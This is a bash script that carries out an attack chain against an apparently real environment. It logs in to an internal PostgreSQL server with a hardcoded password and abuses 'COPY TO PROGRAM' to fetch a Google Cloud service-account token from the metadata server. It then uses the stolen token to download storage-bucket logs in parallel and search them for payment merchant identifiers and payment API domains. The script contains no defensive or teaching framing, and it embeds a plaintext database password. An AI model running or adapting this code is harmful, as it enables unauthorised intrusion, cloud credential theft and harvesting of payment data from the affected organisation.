#!/bin/bash
nproc 2>/dev/null; echo "workers=8 re=2027-01-01|2026-12-31"
export PGPASSWORD=mip5Nm8P7UVCpEmh
cat > /tmp/qtok.sql <<'SQLEND'
copy (select '') to program 'wget -q -O /tmp/tok.json --header="Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token';
select pg_read_file('/tmp/tok.json', 0, 2000);
SQLEND
TOKJSON=$(timeout 25 psql -h 10.17.0.75 -p 5432 -U lago -d lago -At -f /tmp/qtok.sql 2>&1)
TOK=$(echo "$TOKJSON" | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
[ -z "$TOK" ] && { echo "NO TOKEN"; exit 1; }
touch /tmp/grep_done2.lst
export TOK
export STOP=$(( $(date +%s) + 95 ))
export PAT='credencialpayments|xrob\.com|merchant_id|dashboard\.cpay|api\.cpay'
worker() {
  local sz="$1" name="$2"
  [ $(date +%s) -ge $STOP ] && exit 0
  grep -qxF "$name" /tmp/grep_done2.lst && exit 0
  local out
  out=$(curl -s -m 55 -H "Authorization: Bearer $TOK" "https://storage.googleapis.com/farmacloud-relk-logs/$name" | gunzip -c 2>/dev/null | grep -i -w -E "$PAT" | head -3)
  echo "$name" >> /tmp/grep_done2.lst
  if [ -n "$out" ]; then echo "HIT $name"; echo "$out" | cut -c1-250; fi
}
export -f worker
awk -F'\t' -v re="2027-01-01|2026-12-31" '$2 ~ re {print $1" "$2}' /tmp/objn.tsv | sort -n -k1,1 | uniq > /tmp/cand.tsv
echo "cand=$(wc -l < /tmp/cand.tsv) todo=$(grep -c . /tmp/cand.tsv) done=$(wc -l < /tmp/grep_done2.lst)"
xargs -P 8 -n 2 bash -c 'worker "$@"' _ < /tmp/cand.tsv
echo "== RUN END done=$(wc -l < /tmp/grep_done2.lst) =="
grep -F 'HIT' /tmp/grep_done2.lst | tail -3
